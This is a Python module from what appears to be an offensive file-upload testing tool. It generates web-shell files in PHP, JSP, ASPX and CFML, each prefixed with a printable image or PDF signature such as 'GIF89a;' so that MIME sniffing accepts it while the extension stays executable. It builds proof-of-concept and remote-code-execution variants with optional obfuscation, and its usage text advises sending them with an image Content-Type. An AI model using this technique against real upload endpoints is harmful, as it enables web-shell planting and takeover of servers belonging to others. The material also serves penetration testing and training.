"""Printable magic-byte prefixes.

A content filter that calls ``mime_content_type()``/``file`` only reads the
first few bytes. Most image signatures are non-printable, so smuggling them in
front of source code is awkward -- but ``GIF87a``/``GIF89a`` are plain ASCII.
Prepending ``GIF8`` to a script makes the file sniff as an image while the
extension keeps it executable, with no need to build a structurally valid
image the way a polyglot does.

The leading bytes are echoed before the payload output, which is the usual
tell that the trick worked.

Reference: the "Type Filters" section of the HTB File Upload Attacks module.
"""
from __future__ import annotations

from ..core import register, Context, Artifact
from .. import payloads
from ._util import maybe_obf

# Signatures that survive being written as text in front of source code.
PRINTABLE_MAGIC = {
    "gif8": b"GIF8",
    "gif87a": b"GIF87a;",
    "gif89a": b"GIF89a;",
    "pdf": b"%PDF-1.5\n",
    "bmp": b"BM",
    "riff": b"RIFF\x00\x00\x00\x00WEBPVP8 ",
}

# Languages whose parser ignores leading text outside the code tags.
TOLERANT = ("php", "jsp", "aspx", "cfml")


@register("magic-prefix", category="filter-bypass", risk="safe",
          description="Script prefixed with a printable image signature (GIF8...).",
          reference="CWE-434")
def magic_prefix(ctx: Context):
    variants = [("poc", payloads.POC, "safe")]
    if ctx.profile.risk_ceiling != "safe":
        variants.append(("rce", payloads.RCE, "active"))

    for lang in ctx.langs():
        if lang not in TOLERANT:
            continue
        ext = payloads.LANG_EXT.get(lang, lang)
        for kind, table, risk in variants:
            code = table.get(lang)
            if not code:
                continue
            body = maybe_obf(ctx, lang, code).encode()
            for magic_name, magic in PRINTABLE_MAGIC.items():
                yield Artifact(
                    relpath=f"{lang}/magic-prefix/{magic_name}.{kind}.{ext}",
                    data=magic + body,
                    technique="magic-prefix", category="filter-bypass",
                    risk=risk, language=lang,
                    description=f"{magic_name.upper()} signature in front of "
                                f"{lang} {kind}; extension stays executable.",
                    usage="Send with an image Content-Type. The signature bytes "
                          "are echoed before the payload output.",
                    reference="CWE-434",
                )
